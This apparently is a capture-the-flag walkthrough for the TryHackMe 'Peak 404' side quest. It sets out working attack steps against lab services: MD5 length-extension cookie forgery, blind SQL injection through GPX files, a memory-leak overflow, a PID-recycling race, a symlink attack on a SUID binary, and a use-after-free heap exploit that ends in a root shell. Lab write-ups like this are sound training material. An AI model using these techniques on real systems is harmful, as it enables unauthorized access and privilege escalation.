# Side Quest 7 - Peak 404

Created By: Shankar Adhikary (hacker_anna)

Guide for [Side Quest 7: Peak 404](https://tryhackme.com/room/sq7-peak404-hb8ahdfo), from Advent of Cyber 2026. The challenge splits the climb between **RED** and **BLUE** and requires exchanging data between the paths. Use a Kali connected to the TryHackMe VPN and replace the addresses with the ones shown on your instance.

## VPN Preparation

Confirm that the VPN interface is active and that the Permit Office at `http://IP_DA_LAB_MACHINE:8443/` and the intranet on `:8080` respond. The Permit Office binds each path to the **source IP**, without creating a cookie. Therefore, redeem RED and BLUE from two distinct VPN IPs. In the analyzed instance, two profiles belonging to the same account, connected to the lab's region, provided these addresses. Check the route and the source IP before redeeming each permit; after redeeming, only the ports for that path open to the respective IP.

```bash
export TARGET='IP_DA_LAB_MACHINE'
```

To do both paths from the same Kali, the profiles must generate **different VPN addresses** and reach the machine's region. In the analyzed run, the main regional profile used `tun1`; a temporary copy of another profile issued to the same account, with different `auth-user-pass` credentials and the `remote` directive pointed at the same regional server, obtained another IP on `tun2`. Start this second profile with `--route-noexec` so it does not replace the BLUE route. Since both tunnels advertised the same gateway, we pin the room's destination to a separate table for the RED commands run as root:

```bash
# Adjust the interfaces, the gateway and the table to the output of ip addr/ip route on your Kali.
sudo ip route replace REDE_DA_LAB/12 via GATEWAY_VPN dev tun1
sudo ip route add "${TARGET}/32" via GATEWAY_VPN dev tun2 table 123
sudo ip rule add uidrange 0-0 lookup 123 priority 1000
ip route get "$TARGET"             # regular user: BLUE, tun1
sudo ip route get "$TARGET" uid 0  # root: RED, tun2
```

If both profiles receive the **same** IP, do not keep them connected simultaneously: the return route will be unstable. It is also possible to work as a pair, each person with their own VPN. When finished, remove the rule and the route from table 123, shut down the temporary tunnel and restore the previous routes.

## RED: collision after name normalization

Open the intranet on `:8080` and observe the registration and login flow. The registration form accepts a full-width Unicode period: `．` (U+FF0E). Register `expedition．lead` with a password chosen for the lab. When Unicode normalization is applied, the application turns that character into `.` and treats the new registration as `expedition.lead`. The difference between the name validation at registration and its later use creates the identity collision.

Log in with the newly created credentials. Confirm the identity the application presents and open the report that was previously restricted. Download the PNG provided by the report. The image is still valid, but it contains additional data **after the `IEND` chunk**. Extract that tail to recover the RED permit:

```python
from pathlib import Path
import sys

data = Path(sys.argv[1]).read_bytes()
assert data.startswith(b"\x89PNG\r\n\x1a\n")
offset = 8

while offset + 12 <= len(data):
    size = int.from_bytes(data[offset:offset + 4], "big")
    kind = data[offset + 4:offset + 8]
    offset += 12 + size  # size, type, content and CRC
    if kind == b"IEND":
        print(data[offset:].decode("utf-8", errors="replace"))
        break
else:
    raise ValueError("Chunk IEND not found")
```

Save the snippet as `extrair_cauda_png.py` and run `python3 extrair_cauda_png.py <PNG_DO_RELATORIO>`. Check the `THM{...}` value or the corresponding permit in the extracted text, without relying only on the rendered image.

Answer: `[REDACTED]`

## BLUE: length extension on the cookie

Enter the same intranet with the guest account indicated in the onboarding report (`guest` / `summit-guest`) and inspect the session cookie. It has two fields separated by a dot:

```text
base64url(payload).MD5(secret || payload)
```

Decode the first field with Base64URL to check the payload, and keep the **exact bytes** used in the signature. The second field is the hexadecimal digest. Since the server uses MD5 with a **16-byte** secret prefix, a length extension attack is possible without knowing the secret. Append `&role=quartermaster` to the payload using this technique, preserving the MD5 padding between the original payload and the suffix. Tools such as `hash_extender` accept the original payload, the signature, the appended text and the secret length:

```bash
hash_extender --format md5 \
  --data '<PAYLOAD_ORIGINAL>' \
  --signature '<MD5_ORIGINAL>' \
  --append '&role=quartermaster' \
  --secret 16
```

The script [sq7_md5ext.py](scripts/sq7_md5ext.py) reproduces the extension and tests the secret length without installing `hash_extender`:

```bash
python3 scripts/sq7_md5ext.py "http://${TARGET}:8080"
```

Use the new **binary** sequence produced by the tool, including the padding bytes, as input to Base64URL; do not literally encode the `\xNN` escapes that a tool may print. Assemble the cookie with the new digest. When sending it back to the intranet, access `/quartermaster/permit`. Identity is still verified on the server, but the store's authorization reads the last `role` in the forged cookie. The flaw lies in using `MD5(secret || payload)` as a signature; HMAC does not allow this extension.

Download the BLUE permit PNG and extract the bytes after `IEND` using the same procedure used for RED. Keep the permit together with the identification of the side it belongs to. The full text of the proofs does not appear in this guide.

Answer: `[REDACTED]`

## Camp Blue: SQLi and permit reference

The BLUE permit opens the RoutePlanner on `:9200`. Read `/docs`. `POST /routes/upload` accepts GPX routes; an aggregator processes the waypoint names every 30 seconds. The `<name>` field is interpolated into a SQLite query. A lone quote results in `failed`, while a boolean condition terminated with `-- ` appears in `/summary` as `indexed` (true) or `no match` (false):

```xml
<gpx version="1.1">
  <wpt lat="0" lon="0"><name>teste' OR (1=1) -- </name></wpt>
</gpx>
```

To extract text without depending on SQL errors, test each bit of `unicode(substr((QUERY),POS,1))`. The aggregator considers the **128 most recent waypoints** per cycle; 16 positions × 8 bits fit in one batch. The script [sq7_blue_sqli.py](scripts/sq7_blue_sqli.py) generates and decodes these batches. Each `upload` reports a prefix; wait for the next update of `/aggregator` and pass that prefix to `decode`:

```bash
python3 scripts/sq7_blue_sqli.py --base "http://${TARGET}:9200" upload tables 1 16
python3 scripts/sq7_blue_sqli.py --base "http://${TARGET}:9200" decode <PREFIXO>
```

Enumerate `sqlite_master` and `pragma_table_info('stations')`. The `stations` table contains `station_serial` and `enroll_secret_fragment`. Use a query for the value, increasing the offset in blocks of 16 characters until you complete the 64-character hexadecimal secret. Deliver the serial and the secret to the RED path for enrollment in the sensor service.

RoutePlanner accepts `dir=..` in `/aim/references`, revealing `../permit-l2-blue.png` outside the expected directory. Downloading the file is not direct: `/aim/publish` copies the reference to a public bulletin, provided the solution has a valid HMAC-SHA256. Ask the RED path for the aiming key issued by `sensord` and check its fingerprint at `/aim/key`. Sign the **exact bytes** of the compact JSON sent in the `solution` field:

```python
import hashlib, hmac, json

solution = json.dumps({"station": 4291, "azimuth_mrad": 1180,
                       "reference": "../permit-l2-blue.png"},
                      separators=(",", ":"))
mac = hmac.new(bytes.fromhex("<CHAVE_DE_MIRA_HEX>"),
               solution.encode(), hashlib.sha256).hexdigest()
print(solution, mac)
```

Submit `solution` and `mac` via form to `POST /aim/publish`; follow the bulletin URL returned and download `/reference`. Extract the PNG tail after `IEND` to obtain the Camp Blue permit. Redeem it at the Permit Office from the **BLUE IP**.

Answer: `[REDACTED]`

## Camp Red: MST1 protocol and enrollment

The RED permit opens the sensor collector on `:9100` and the administrative port on `:9101`. The collector's banner provides bytes to download the protocol note and a PCAP capture. The note describes a 12-byte header, big endian: `MST1`, operation, flags, payload length, sample count and station serial. The capture shows eight-byte samples: serial (`u16`), channel (`u16`) and value (`i32`).

A `SUBMIT` record (`op=0x02`) with `payload_len=0` and `sample_count=8192` causes an overflow in the 16-bit validation. The response includes 65536 bytes of memory. Build the header with `struct.pack('>4sBBHHH', b'MST1', 2, 0, 0, 8192, serial)`; read the response as **12 bytes of header, 4 bytes of real length big endian, and the body with that length**. The `payload_len` field of the response header is not the real size. Search for `aim-hmac-key/v3` in the body and recover the 32 aiming key bytes near that marker. Check the four-byte SHA-256 prefix against the fingerprint reported at `/aim/key` on Camp Blue; deliver this key to the BLUE path.

The administrative service accepts `ENROLL <serial> <token>` and then `DIAG`. The serial and the secret come from the `stations` table on Camp Blue. The token is the first group of 32 hexadecimal characters of `HMAC-SHA256`, with the **key equal to the ASCII text of the hexadecimal secret**, message `station-<serial>`:

```python
import hashlib, hmac

serial = "<SERIAL_DO_CAMP_BLUE>"
secret = "<SEGREDO_HEX_DO_CAMP_BLUE>"
token = hmac.new(secret.encode(), f"station-{serial}".encode(),
                 hashlib.sha256).hexdigest()[:32]
print(f"ENROLL {serial} {token}")
```

Send `ENROLL` over a TCP connection to `:9101`, wait for `OK` and send `DIAG` on the same connection. The diagnostic delivers a PNG in Base64. Decode it and extract the tail after `IEND` to obtain the Camp Red permit. Redeem it at the Permit Office from the **RED IP**.

Answer: `[REDACTED]`

## High Camp Blue: signing key and maintenance

The L2 BLUE permit opens SSH on `:2202` for the initial user indicated by the Permit Office. Read `~/NOTES.txt` and `/opt/blue-archive/doc/maintctl.7`. The old binary `/opt/blue-archive/bin/cfg-sign` contains the `cfg-sign/v2` key, which is needed on the RED path. Copy it to the Kali and examine the routine that builds the 32 bytes: in the analyzed version, it starts from the `u32` at `0x4010` combined by XOR with `0x2709dff9`; for each byte it updates an LCG via `v = v * 0x19660d + 0x3c6ef35f` (modulo `2^32`) and applies XOR between `rodata[0x2280+i]`, `i*0x3b` and `v>>24`. Check the offsets in your copy and validate the reconstructed key with `cfg-sign --verify` before sending it to the partner. The BLUE path, in turn, needs the `maint-op/v1` key from the RED repository to sign a request to the maintenance socket.

The `maintctl` service accepts `MAINT-RUN <pid> <mac>` at `/run/maintctl/maintctl.sock`. The MAC is HMAC-SHA256 over `MAINT-RUN <pid>`, without a newline, using the 32 bytes of the maintenance key. It also verifies the PID of the connecting process; only a PID it assigned to a `maint-helper` is authorized. The audit log `/var/log/maintctl.audit` records that PID. Because the check uses only the **number** and not the identity of the process, fast PID recycling allows another process to obtain the same number while the helper's authorization is still valid. In the analyzed run, about **4096 forks in under two seconds** reached the audited PID.

Place your SSH public key in `/opt/blue-archive/incoming/operator.pub` before running the maintenance: the hook installs it in the `engineer-blue` account. Copy the code [sq7_maint_pid_race.c](scripts/sq7_maint_pid_race.c) to the BLUE host. It watches for new records via `inotify`, computes the HMAC for the newly authorized PID, creates processes until that PID is recycled, and only the child with the matching PID calls the UNIX socket. Provide the `maint-op/v1` key recovered on the RED path as **64 hexadecimal characters** on the command line; no key is embedded in the code:

```bash
cc -O2 -Wall -Wextra -o /tmp/sq7_maint_pid_race sq7_maint_pid_race.c -lcrypto
/tmp/sq7_maint_pid_race '<64_HEX_DA_CHAVE_MAINT_OP>'
```

Start the program before the next creation of the helper and confirm in the output `MATCH` that `MAINT-RUN` was accepted. Then access `engineer-blue` with the private key matching the installed public key and look for the proof PNG. The full flag remains outside this guide.

Answer: `[REDACTED]`

## High Camp Red: template cache via symlink

The L2 RED permit opens SSH on `:2201` for the initial user indicated by the Permit Office. In `/opt/red-operator-kit/maint-tools.git` there is an orphaned Git *pack* without an index. Copy it to a temporary folder and use `git index-pack` to recover the objects; an old commit contains `keys/maint-op.key`. Deliver the 32 bytes of that key to the BLUE path.

To reach `engineer-red`, use the `cfg-sign/v2` key received from BLUE. The directory `/var/lib/sensor/templates` is writable by the group of the initial account. Create there a template `<nome>.pub` whose content is your SSH public key. Then create `<nome>.pub.norm` as a symlink to `/home/engineer-red/.ssh/authorized_keys`. Compute HMAC-SHA256, using the **bytes** of `cfg-sign/v2` as the key, over the absolute path of the template, and write an import bundle:

```text
#!include /var/lib/sensor/templates/<nome>.pub sig=<HMAC_HEX>
```

Run `sensorctl --import /tmp/<bundle>` on the initial account. The SUID binary writes the `.norm` cache following the symlink, which installs your public key into the `authorized_keys` of `engineer-red`. Log in via SSH with your private key, read the PNG in the account's home directory and extract the tail after `IEND` to obtain the High Camp RED flag. Remove the temporary template and symlink after reading.

Answer: `[REDACTED]`

## Summit

After obtaining `engineer-red` and `engineer-blue`, analyze the Key Lock service **on the High Camp machine itself**. Both accounts share `/tmp` and the host's `time.monotonic_ns()` clock. The RED slot serves on `127.0.0.1:9400`; BLUE, on `127.0.0.1:9401`. Transfer the four scripts [scheduler](scripts/sq7_keylock_schedule.py), [TURN and leak reader](scripts/sq7_keylock_turn.py), [NOTE BLUE](scripts/sq7_keylock_blue_note.py) and [final RED ABORT](scripts/sq7_keylock_final_abort.py) to a directory accessible by both accounts, preserving the `scripts/` subfolder. All commands below run **on High Camp**, in separate SSH sessions, from the parent directory of `scripts/`. Before each round, remove only the deadline file for that round, start the processes, wait for **all** of them to print `ARMED` and then publish the deadline. The examples use 6 seconds of preparation:

```bash
python3 scripts/sq7_keylock_schedule.py --file /tmp/sq7_turn_at_ns --delay 6
```

Key Lock requires that both `TURN summit` arrive within the same **12 ms** window. A reconnaissance round can reproduce the normal opening: on RED, run `python3 scripts/sq7_keylock_turn.py 9400 summit --deadline-file /tmp/sq7_turn_at_ns`; on BLUE, run the same command with port `9401`. After both are armed, schedule `/tmp/sq7_turn_at_ns` with the command above. Inspect the `standard` policy with mode `0755` and the responses from both slots. For the exploration, run the following rounds in the indicated order, using a new deadline file for each one.

The analysis of `keylockd` reveals a *use after free* on an object from `malloc(0x50)`: after reaching the `BOTH` state, the daemon sleeps about **4 ms** before using the object again. In that interval, the partner's `ABORT` frees the object; `NOTE` on the **same socket and thread** reallocates it. Each race requires **two simultaneous TURNs**, RED and BLUE, to reach `BOTH` before the ABORT/NOTE on a third socket. First obtain the PIE base with a 48-byte `NOTE`. In separate sessions, run the three processes and, when all show `ARMED`, schedule `/tmp/sq7_pie_at_ns`:

```bash
# RED, on engineer-red
python3 scripts/sq7_keylock_turn.py 9400 leak --leak-size 48 --deadline-file /tmp/sq7_pie_at_ns

# BLUE, on engineer-blue: second TURN, same deadline
python3 scripts/sq7_keylock_turn.py 9401 leak --deadline-file /tmp/sq7_pie_at_ns

# BLUE, in another engineer-blue session: ABORT and NOTE on the same socket
python3 scripts/sq7_keylock_blue_note.py --size 48 --offset-ns 2000000 \
  --deadline-file /tmp/sq7_pie_at_ns

# In another High Camp session, after everyone is armed
python3 scripts/sq7_keylock_schedule.py --file /tmp/sq7_pie_at_ns --delay 6
```

The two `TURN leak` commands arrive at the marked instant; the second BLUE process sends a 48-byte `ABORT` and `NOTE` 2 ms later. The RED script locates the six leaked bytes after the marker and computes `PIE_BASE = LEAK_PTR - 0x5be0`. If the marker does not appear, repeat with a new deadline; the race depends on scheduling.

**Only then** leak the H3 heap block. Remove any old `/tmp/sq7_fake_policy_hex` so that the BLUE handler does not proceed before the right time. Run:

```bash
# RED, on engineer-red
python3 scripts/sq7_keylock_turn.py 9400 leak --leak-size 32 --deadline-file /tmp/sq7_heap_at_ns

# BLUE, on engineer-blue: second TURN, same deadline
python3 scripts/sq7_keylock_turn.py 9401 leak --deadline-file /tmp/sq7_heap_at_ns

# BLUE, in another engineer-blue session: keep this session open
python3 scripts/sq7_keylock_blue_note.py --size 32 --offset-ns 1000000 \
  --deadline-file /tmp/sq7_heap_at_ns --policy-file /tmp/sq7_fake_policy_hex

# After everyone is armed
python3 scripts/sq7_keylock_schedule.py --file /tmp/sq7_heap_at_ns --delay 6
```

RED calculates `H3_POLICY_ADDR = LEAK_PTR - 0x38`. Save the address **from the current run** and keep the BLUE process open, waiting for the fake policy. Do not run another leak `NOTE` after this step, as it may free or replace the H3 block.

Assemble the 32-byte policy with pointers relative to the leaked PIE. Mode `0o4755` is the goal; the other fields reproduce the layout observed in the binary. Create `/tmp/sq7_fake_policy_hex` **only after** calculating the addresses of the current run, to release the BLUE session that is waiting. It sends `NOTE 00` and then `NOTE <hex>` on the same socket, reallocating the H3 block with the fake policy:

```bash
python3 - <<'PY'
from pathlib import Path
import os
import struct

pie = int('<PIE_BASE_HEX>', 16)
policy = struct.pack('<QIII4xQ', pie + 0x40c9, 0, 0, 0o4755, pie + 0x4169)
assert len(policy) == 32
destination = Path('/tmp/sq7_fake_policy_hex')
temporary = destination.with_name(destination.name + '.tmp')
temporary.write_text(policy.hex() + '\n', encoding='ascii')
os.replace(temporary, destination)
PY
```

In the final round, RED and BLUE send `TURN summit` at the deadline, and another RED socket sends `ABORT` followed by a 56-byte `NOTE` 1 ms later. The ABORT and NOTE must be on the same RED socket. The RED script builds a fake TURN object with magic `0x4b45594c4f434b32`, state `BOTH`, `name_ptr = PIE_BASE + 0x40c9` and a policy pointer equal to `H3_POLICY_ADDR`. Start the three commands, wait for all of them to print `ARMED` and schedule `/tmp/sq7_final_at_ns`:

```bash
# BLUE, on engineer-blue
python3 scripts/sq7_keylock_turn.py 9401 summit --deadline-file /tmp/sq7_final_at_ns

# RED, on engineer-red: first TURN
python3 scripts/sq7_keylock_turn.py 9400 summit --deadline-file /tmp/sq7_final_at_ns

# RED, in another engineer-red session: ABORT and NOTE on the same socket
python3 scripts/sq7_keylock_final_abort.py --pie '<PIE_BASE_HEX>' \
  --h3 '<H3_POLICY_ADDR_HEX>' --deadline-file /tmp/sq7_final_at_ns

# After everyone is armed
python3 scripts/sq7_keylock_schedule.py --file /tmp/sq7_final_at_ns --delay 6
```

Confirm that `/usr/local/bin/beacon-release` received mode `4755` with `stat -c '%a %U:%G %n' /usr/local/bin/beacon-release`. This binary assumes UID/GID 0 and runs `bash -p`, reading commands from stdin. From the Kali, using the `engineer-red` key, the invocation below runs `id` and looks for the proof in the tail of `/root/flag5.png`. The flag text stays out of this guide; for an exact extraction, locate the end of `IEND` as in the previous PNGs:

```bash
printf 'id\ntail -c 120 /root/flag5.png | strings\n' | \
  ssh -i <CHAVE_PRIVADA_RED> -p 2201 -o IdentitiesOnly=yes \
  engineer-red@<HOST_HIGH_CAMP> '/usr/local/bin/beacon-release'
```

In the room, the questions appear in this order: RED base, BLUE base, Camp Red, Camp Blue, High Camp Red, High Camp Blue and summit.

Answer: `[REDACTED]`

## Auxiliary Files

The extractor `extrair_cauda_png.py` is the Python snippet from the RED section; save it locally to reuse it for the other PNGs. The scripts published for this mission are:

- [sq7_md5ext.py](scripts/sq7_md5ext.py) - reproduces the MD5 length extension of the BLUE cookie.
- [sq7_blue_sqli.py](scripts/sq7_blue_sqli.py) - generates the GPX batches and decodes the SQLi result.
- [sq7_maint_pid_race.c](scripts/sq7_maint_pid_race.c) - tests the recycling of the PID authorized by `maintctl`.
- [sq7_keylock_schedule.py](scripts/sq7_keylock_schedule.py) - publishes the common instant for the Key Lock rounds.
- [sq7_keylock_turn.py](scripts/sq7_keylock_turn.py) - sends `TURN` and reads the leak.
- [sq7_keylock_blue_note.py](scripts/sq7_keylock_blue_note.py) - sends `ABORT` and `NOTE` through the BLUE socket.
- [sq7_keylock_final_abort.py](scripts/sq7_keylock_final_abort.py) - sends the fake object through the RED socket in the final round.

[Back to the 2026 Side Quests](README.md)
